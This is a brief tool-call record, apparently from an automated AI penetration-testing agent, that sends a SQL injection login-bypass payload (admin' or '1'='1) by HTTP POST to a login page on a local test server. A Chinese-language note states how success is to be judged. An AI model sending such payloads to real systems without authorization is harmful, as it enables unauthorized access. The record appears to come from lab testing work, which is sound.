# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 对比基线（无Set-Cookie/无跳转/含Access Restricted），有差异即绕过成立","directly_call_identifier":"sqli_universal_password_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' or '1'='1\u0026password=admin' or '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32880/index.php"},"identifier":"sqli_universal_password_1","next_movements":[{"id":"sqli_universal_p1","op":"doing"}]}
```

